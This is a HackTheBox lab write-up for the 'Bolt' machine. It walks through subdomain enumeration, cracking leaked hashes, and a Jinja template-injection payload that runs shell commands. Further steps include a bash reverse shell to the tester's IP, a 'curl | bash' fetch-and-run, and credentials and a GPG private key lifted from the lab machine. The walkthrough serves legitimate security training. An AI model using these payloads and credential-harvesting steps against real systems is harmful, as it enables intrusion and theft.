---
title: "Bolt HackTheBox Writeup: SSTI and Passbolt Credential Recovery"
description: >-
  Bolt HackTheBox Medium Linux machine writeup covering Information Leakage,
  Subdomain Enumeration, SSTI (Server Side Template Injection), Abusing
  PassBolt, with practical enumeration, exploitation, foo
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - bolt
  - information-leakage
  - subdomain-enumeration
  - ssti-server-side-template-injection
  - abusing-passbolt
  - abusing-gpg
  - penetration-testing
  - privilege-escalation
---

# Bolt

{% embed url="https://app.hackthebox.com/machines/384" %}

{% hint style="warning" %}
**Skills:**

* Information Leakage
* Subdomain Enumeration
* SSTI (Server Side Template Injection)
* Abusing PassBolt
* Abusing GPG
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (1050).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/{C1BA7573-926A-4AA9-90A2-B71045A78A99}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -Pn -n --min-rate 5000 -vvv 10.10.11.114 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{67BAA2AB-0A85-4D52-9FD8-B1B5E71D0A41}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22,80,443)

<figure><img src="../../../.gitbook/assets/{874105A4-F7EA-4469-BF1E-525CDC7782AA}.png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80,443 10.10.11.114 -oN targeted
```

<figure><img src="../../../.gitbook/assets/{8DDEA6FA-DF23-494B-9ABF-CB35CDC63A3D}.png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, we insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/{68881ED4-2E7B-4B79-B6F2-CAC954D71F38}.png" alt="" width="563"><figcaption></figcaption></figure>

### Port 80

<figure><img src="../../../.gitbook/assets/{50AE69EF-FD85-4FD5-9D0B-10E4A2142367}.png" alt=""><figcaption></figcaption></figure>

We attempt to create an account, but receive an "Internal Server Error".

<figure><img src="../../../.gitbook/assets/{3799CB8F-DE0C-426E-865A-D51219116F3A}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{E2B09E0B-96B5-46B9-98E8-1AC3DC6D63B5}.png" alt=""><figcaption></figcaption></figure>

**List of possible users:**

* Joseph Garth
* Bonnie Green
* Jose Leos

<figure><img src="../../../.gitbook/assets/{6B314CCA-9DBA-4C1B-A7E3-4CDA066E09D1}.png" alt=""><figcaption></figcaption></figure>

We are offered to download a `.tar` Docker image, including a basic web package to start a project with an elegant design.

<figure><img src="../../../.gitbook/assets/image (1051).png" alt=""><figcaption></figcaption></figure>

**Directory search:**

We perform a directory search with `gobuster`:

```bash
gobuster dir -u http://bolt.htb  -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

Nothing interesting was found.

<figure><img src="../../../.gitbook/assets/{4EAD33E8-B3E6-463C-983B-A7E89574053F}.png" alt=""><figcaption></figcaption></figure>

**Subdomain search:**

We search for subdomains with `gobuster`:

```bash
gobuster vhost -u http://bolt.htb  --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100
```

Subdomains found:

* `demo.bolt.htb`
* `mail.bolt.htb`

<figure><img src="../../../.gitbook/assets/{3AE9A9D2-35A7-40E8-B415-A9B8402CA89E}.png" alt=""><figcaption></figcaption></figure>

We add them to the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/{66F3CE95-B6EE-48F6-B4AE-257B125321FD}.png" alt="" width="563"><figcaption></figcaption></figure>

**`http://mail.blolt.htb`**

<figure><img src="../../../.gitbook/assets/{F7563CE3-396A-4658-8B61-903615C4F50D}.png" alt="" width="563"><figcaption></figcaption></figure>

**`http://demo.bolt.htb:`**

<figure><img src="../../../.gitbook/assets/{6224C840-7C32-4A60-A8F6-9877A6DFE8A0}.png" alt="" width="563"><figcaption></figcaption></figure>

### Information Leakage (image.tar)

We are looking for sensitive information in the Docker file `.tar` which contains folders with file `json`, file `layer.tar` and version.

<figure><img src="../../../.gitbook/assets/{960D138D-0A1E-4FDC-A952-392D816CC386}.png" alt=""><figcaption></figcaption></figure>

**File extraction:**

We extract the files from `layer.tar` as follows:

```bash
mkdir extracted_layers
```

```bash
find . -name "layer.tar" -exec tar -xvf {} -C extracted_layers /;
```

<figure><img src="../../../.gitbook/assets/{AA747C6A-4D75-4795-B0EC-A5F5247ED17B}.png" alt=""><figcaption></figcaption></figure>

We open the `db.sqlite3` database:

```sql
sqlite3 db.sqlite3 

.tables
Select * from user
```

We find a user `admin` with a hashed password:

* `id`: Unique user identifier.
* `username`: Username (`admin` in this case).
* `email`: Associated email address (`admin@bolt.htb`).
* `password`: Hashed password (`$1$sm1RceCh$rSd3PygnS/6jlFDfF2J5q.`).

<figure><img src="../../../.gitbook/assets/{929F3FE9-ADBB-470E-9816-CA2C70AD8C6E}.png" alt="" width="468"><figcaption></figcaption></figure>

We decrypt the password with `john`:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

`admin:deadbolt`

<figure><img src="../../../.gitbook/assets/{9FABE644-09A6-4379-949C-22C7F59CAAAE}.png" alt="" width="563"><figcaption></figcaption></figure>

We log into the admin panel but don't find anything interesting except that it uses Flask.

<figure><img src="../../../.gitbook/assets/image (1052).png" alt=""><figcaption></figcaption></figure>

**Search for invitation code:**

<figure><img src="../../../.gitbook/assets/{D735E385-B367-4CD9-9657-93078B3FDEDE}.png" alt="" width="529"><figcaption></figcaption></figure>

We are looking for the invitation code in the extracted files:

```bash
grep -ri "invite_code" .
```

<figure><img src="../../../.gitbook/assets/image (1054).png" alt=""><figcaption></figcaption></figure>

A Python file contains the invitation code:

`XNSS-HSJW-3NGU-8XTJ`

<figure><img src="../../../.gitbook/assets/image (1055).png" alt=""><figcaption></figcaption></figure>

We create a new user account `jordan` with password `Jordan1234`, then we have access to the inbox and the admin panel demo.

<figure><img src="../../../.gitbook/assets/{FE85444A-FC13-4D30-A12E-298927179A9C}.png" alt="" width="563"><figcaption></figcaption></figure>

* `user: jordan`
* `password: Jordan1234`

<figure><img src="../../../.gitbook/assets/{9CE4F043-5290-4B84-A790-078DE32531FC}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{84799957-5B78-48DB-980D-89B8EBE1E8DA}.png" alt=""><figcaption></figcaption></figure>

## Vulnerability SSTI :

Looking at the configuration, we notice that if we change our configuration name, a confirmation email is sent. This may be an opportunity for an SSTI attack.

<figure><img src="../../../.gitbook/assets/{2BB8282B-D96C-477A-94AA-F84F42D9E87A}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1056).png" alt=""><figcaption></figcaption></figure>

We test with a typical payload:

```bash
{{ 9*9 }}
```

If the result is `81`, the application is vulnerable.

<figure><img src="../../../.gitbook/assets/{4D64E440-FB15-432F-9398-64C20AE06B77}.png" alt=""><figcaption></figcaption></figure>

We confirm that the application is vulnerable and test command injection with a payload from `payloadallthethings`:

{% embed url="https://github.com/swisskyrepo/PayloadsAllTheThings" %}

Order ID:

```bash
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

<figure><img src="../../../.gitbook/assets/{51A5257C-4305-4C9B-A545-1E23210599D1}.png" alt=""><figcaption></figcaption></figure>

We successfully execute a reverse shell by listening on port 443:

```bash
nc -nlvp 443
```

We create a `index.html` file with the following content to execute a reverse shell

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.3/443 0>&1
```

Then we start an HTTP server with Python:

```bash
python3 -m http.server 80
```

We send the payload with `curl` to retrieve and execute the command:

```bash
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('curl 10.10.14.3 | bash').read() }}
```

<figure><img src="../../../.gitbook/assets/{F035C0DC-C166-405E-852C-744974C4FCE7}.png" alt=""><figcaption></figcaption></figure>

**Terminal Stabilization :**

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### Stabilize the shell for more comfortable work. <a href="#stabilize-the-shell" id="stabilize-the-shell"></a>

## Privilege Escalation :

As user `www-data`, we are attempting to elevate our privileges to gain root access.

### Initial enumeration with LinPEAS

You used LinPEAS to identify potential vulnerabilities in the system.

{% embed url="https://github.com/peass-ng/PEASS-ng/releases" %}

Commands executed:

```bash
python3 -m http.server 555
```

```bash
wget http://10.10.14.3:555/linpeas.sh
```

<figure><img src="../../../.gitbook/assets/{09D2CED3-7126-42F8-83CD-00331446F53B}.png" alt=""><figcaption></figcaption></figure>

LinPEAS revealed a configuration file containing sensitive information:

`/etc/passbolt/passbolt.php`

* `host :localhost`
* `port : 3306`
* `username : passbolt`
* `password : rT2;jW7<eY8!dX8}pQ8%`
* `database : passboltdb`

<figure><img src="../../../.gitbook/assets/{9A160287-A046-4CAC-BC10-46539ED7A545}.png" alt=""><figcaption></figcaption></figure>

### **Connection to the MySQL database**

Using the information to connect to the database:

```bash
mysql -h localhost -P 3306 -u passbolt -p 

rT2;jW7<eY8!dX8}pQ8%
```

#### **Analysis of tables in the database**

<figure><img src="../../../.gitbook/assets/{3857F5A8-3EE6-4379-ABBF-71D844134919}.png" alt=""><figcaption></figcaption></figure>

* **`users`**: Contains users.

<table data-header-hidden data-full-width="true"><thead><tr><th width="125"></th><th width="112"></th><th width="124"></th><th width="101"></th><th width="109"></th><th width="110"></th><th></th></tr></thead><tbody><tr><td><code>id</code></td><td><code>role_id</code></td><td><code>username</code></td><td><code>active</code></td><td><code>deleted</code></td><td><code>created</code></td><td><code>modified</code></td></tr><tr><td><code>4e184ee6-e436-47fb-91c9-dccb57f250bc</code></td><td><code>1cfcd300-0664-407e-85e6-c11664a7d86c</code></td><td><code>eddie@bolt.htb</code></td><td>1</td><td>0</td><td>2021-02-25 21:42:50</td><td>2021-02-25 21:55:06</td></tr><tr><td><code>9d8a0452-53dc-4640-b3a7-9a3d86b0ff90</code></td><td><code>975b9a56-b1b1-453c-9362-c238a85dad76</code></td><td><code>clark@bolt.htb</code></td><td>1</td><td>0</td><td>2021-02-25 21:40:29</td><td>2021-02-25 21:42:32</td></tr></tbody></table>

* **`secrets`**: Encrypted messages (potentially exploitable later).

<figure><img src="../../../.gitbook/assets/{34BBF05A-358F-41A2-B12C-162ED65D1EC6}.png" alt=""><figcaption></figcaption></figure>

* **`gpgkeys`**: Contains public keys (can be used in certain scenarios).

<figure><img src="../../../.gitbook/assets/image (2476).png" alt=""><figcaption></figcaption></figure>

Attempting to connect with `eddie`:

```bash
su eddie
```

* **Password**: `rT2;jW7<eY8!dX8}pQ8%`
* Access to user `eddie` obtained

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{DCA41730-F360-4E3F-BA61-5763E9B3DD00}.png" alt="" width="563"><figcaption></figcaption></figure>

### Reusing LinPEAS (user eddie)

After gaining access to user `eddie`, we reuse **LinPEAS** to explore the system for potential SSH keys or other useful clues.

<figure><img src="../../../.gitbook/assets/{5DA3297E-E8D9-46D7-BC17-42937D5CA190}.png" alt=""><figcaption></figcaption></figure>

**File found**: A log file containing potential SSH keys:

`/home/eddie/.config/google-chrome/Default/Local Extension Settings/didegimhafipceonhjepacocaffmoppf/000003.log`

<figure><img src="../../../.gitbook/assets/image (2477).png" alt=""><figcaption></figcaption></figure>

### Message decryption with GPG

**GPG Private Key**: We use the **GPG** tool to import the private key and attempt to decrypt the encrypted message in the `secrets` table in the `passboltdb` database.

```
-----BEGIN PGP PRIVATE KEY BLOCK-----
Version: OpenPGP.js v4.10.9
Comment: https://openpgpjs.org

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
PSwYYWlAywj5
=cqxZ
-----END PGP PRIVATE KEY BLOCK-----
```

#### Extracting the private key hash

To be able to use the private key, we must first obtain its **hash**. We use the **gpg2john** tool to extract the private key hash:

```bash
gpg2john private.key > hash
```

<figure><img src="../../../.gitbook/assets/{CE528E3F-E6E1-4DE6-94D9-8329FED9A827}.png" alt=""><figcaption></figcaption></figure>

**Brute force private key password with `john`**

We use **John the Ripper** to perform a dictionary attack and discover the private key password. We use the wordlist **rockyou.txt** for this:

```bash
john -wordlist=/usr/share/wordlists/rockyou.txt hash
```

**Password found**: `merrychristmas`

<figure><img src="../../../.gitbook/assets/image (2478).png" alt=""><figcaption></figcaption></figure>

#### Importing the private key and decrypting the message

We import the private key with **gpg**

```bash
gpg --import private.key
```

<figure><img src="../../../.gitbook/assets/{5EA14975-3046-488B-A1E8-E7F78D4264F6}.png" alt=""><figcaption></figcaption></figure>

Then, we decrypt the encrypted message (probably contained in the `message.txt` file retrieved from the `secrets` database):

```bash
gpg --decrypt message.txt
```

**Root password found**: `Z(2rmxsNW(Z?3=p/9s`

<figure><img src="../../../.gitbook/assets/image (2479).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt

<figure><img src="../../../.gitbook/assets/image (2480).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{375D3F1A-893C-4770-A12A-6868615E7521}.png" alt="" width="529"><figcaption></figcaption></figure>
